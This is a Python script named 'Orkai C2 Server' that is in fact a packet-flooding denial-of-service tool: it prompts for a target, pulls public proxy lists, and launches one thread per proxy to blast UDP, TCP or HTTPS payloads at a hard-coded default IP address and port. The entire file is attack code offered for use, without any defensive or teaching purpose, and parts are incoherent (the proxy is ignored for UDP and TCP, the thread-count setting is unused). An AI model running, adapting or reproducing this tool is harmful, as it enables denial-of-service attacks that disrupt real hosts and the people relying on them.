# ────── src/c2_server.py ──────
#!/usr/bin/env python3
# -------------------------------------------------------------
#  Orkai C2 Server – Python implementation
# -------------------------------------------------------------
import os
import sys
import argparse
import socket
import struct
import threading
import time
import subprocess
from pathlib import Path
import requests
from tqdm import tqdm

# ------------------------------------------------------------------
#  Constants
# ------------------------------------------------------------------
DEFAULT_PROXY_URL   = "https://www.proxy-list.download/api/v1/get?type=http"
DEFAULT_PROXY_FILE  = Path("src/config/proxies.txt")
DEFAULT_TARGET_IP   = "151.106.13.186"
DEFAULT_TARGET_PORT = 973
DEFAULT_PACKET_COUNT= 10
DEFAULT_PAYLOAD_SIZE= 512
DEFAULT_ATTACK_TYPE = "udp"   # options: udp | tcp | https
DEFAULT_CONCURRENT  = 4

# ------------------------------------------------------------------
#  Ensure required packages are installed
# ------------------------------------------------------------------
def ensure_dependencies() -> None:
    """Install required packages if missing."""
    try:
        import requests
    except ImportError:
        subprocess.check_call([sys.executable, "-m", "pip", "install",
                               "-r", "src/config/requirements.txt"])
    try:
        import tqdm
    except ImportError:
        subprocess.check_call([sys.executable, "-m", "pip", "install",
                               "-r", "src/config/requirements.txt"])

# ------------------------------------------------------------------
#  Fetch proxy list from a public provider
# ------------------------------------------------------------------
def fetch_proxy_list(url: str, file_path: Path) -> None:
    """Download proxy list and write to file."""
    print(f"[+] Fetching proxies from {url} …")
    r = requests.get(url, timeout=10)
    r.raise_for_status()
    proxies = r.text.strip().splitlines()
    with file_path.open("w") as f:
        for p in proxies:
            f.write(p.strip() + "\n")
    print(f"[+] Saved {len(proxies)} proxies to {file_path}")

# ------------------------------------------------------------------
#  Load proxies from file
# ------------------------------------------------------------------
def load_proxies(file_path: Path) -> list[str]:
    if not file_path.is_file() or not file_path.read_text().strip():
        fetch_proxy_list(DEFAULT_PROXY_URL, file_path)
    with file_path.open("r") as f:
        proxies = [line.strip() for line in f if line.strip()]
    print(f"[+] Loaded {len(proxies)} proxies")
    return proxies

# ------------------------------------------------------------------
#  Validate a proxy (simple UDP/TCP test)
# ------------------------------------------------------------------
def validate_proxy(proxy: str) -> bool:
    """Send a tiny UDP packet to the target to verify connectivity."""
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.settimeout(2)
        sock.sendto(b"ping", ("151.106.13.186", 973))
        sock.close()
        return True
    except Exception as e:
        print(f"[-] Proxy {proxy} failed: {e}")
        return False

# ------------------------------------------------------------------
#  Send a packet via UDP
# ------------------------------------------------------------------
def send_udp_packet(proxy: str, target_ip: str, target_port: int,
                    payload: bytes) -> None:
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.settimeout(5)
    sock.sendto(payload, (target_ip, target_port))
    sock.close()

# ------------------------------------------------------------------
#  Send a packet via TCP
# ------------------------------------------------------------------
def send_tcp_packet(proxy: str, target_ip: str, target_port: int,
                    payload: bytes) -> None:
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(5)
    sock.connect((target_ip, target_port))
    sock.sendall(payload)
    sock.close()

# ------------------------------------------------------------------
#  Send a packet via HTTPS
# ------------------------------------------------------------------
def send_https_packet(proxy: str, target_ip: str, target_port: int,
                      payload: bytes, url_path: str="/") -> None:
    proxies = {"http": f"http://{proxy}", "https": f"https://{proxy}"}
    r = requests.post(f"https://{target_ip}:{target_port}{url_path}",
                       data=payload, proxies=proxies, timeout=5)
    r.raise_for_status()

# ------------------------------------------------------------------
#  Worker thread
# ------------------------------------------------------------------
def worker(proxy: str, attack_type: str, packet_count: int,
           payload_size: int, target_ip: str, target_port: int,
           progress_bar: tqdm) -> None:
    payload = struct.pack(f"{payload_size}s", bytes([0xAA] * payload_size))
    for _ in range(packet_count):
        if attack_type == "udp":
            send_udp_packet(proxy, target_ip, target_port, payload)
        elif attack_type == "tcp":
            send_tcp_packet(proxy, target_ip, target_port, payload)
        elif attack_type == "https":
            send_https_packet(proxy, target_ip, target_port, payload)
        progress_bar.update(1)

# ------------------------------------------------------------------
#  Main entry point
# ------------------------------------------------------------------
def main() -> None:
    # 1. Interactive UI (Putty prompt)
    print("=== Orkai C2 Server ===")
    target_ip   = input(f"Target IP [{DEFAULT_TARGET_IP}]: ") or DEFAULT_TARGET_IP
    target_port = int(input(f"Target port [{DEFAULT_TARGET_PORT}]: ") or DEFAULT_TARGET_PORT)
    attack_type = input(f"Attack type (udp|tcp|https) [{DEFAULT_ATTACK_TYPE}]: ") or DEFAULT_ATTACK_TYPE
    proxy_file  = input(f"Proxy config file [{DEFAULT_PROXY_FILE}]: ") or str(DEFAULT_PROXY_FILE)
    packet_count= int(input(f"Packets per proxy [{DEFAULT_PACKET_COUNT}]: ") or DEFAULT_PACKET_COUNT)
    payload_size= int(input(f"Payload size (bytes) [{DEFAULT_PAYLOAD_SIZE}]: ") or DEFAULT_PAYLOAD_SIZE)
    concurrent  = int(input(f"Concurrent threads [{DEFAULT_CONCURRENT}]: ") or DEFAULT_CONCURRENT)

    ensure_dependencies()

    proxies = load_proxies(Path(proxy_file))
    total_packets = len(proxies) * packet_count
    progress = tqdm(total=total_packets,
                    desc=f"Sending {attack_type.upper()} packets")

    threads = []
    for proxy in proxies:
        t = threading.Thread(target=worker,
                             args=(proxy, attack_type, packet_count,
                                   payload_size, target_ip,
                                   target_port, progress))
        t.start()
        threads.append(t)

    for t in threads:
        t.join()

    progress.close()
    print(f"[+] Completed sending {total_packets} packets to "
          f"{target_ip}:{target_port}")

if __name__ == "__main__":
    main()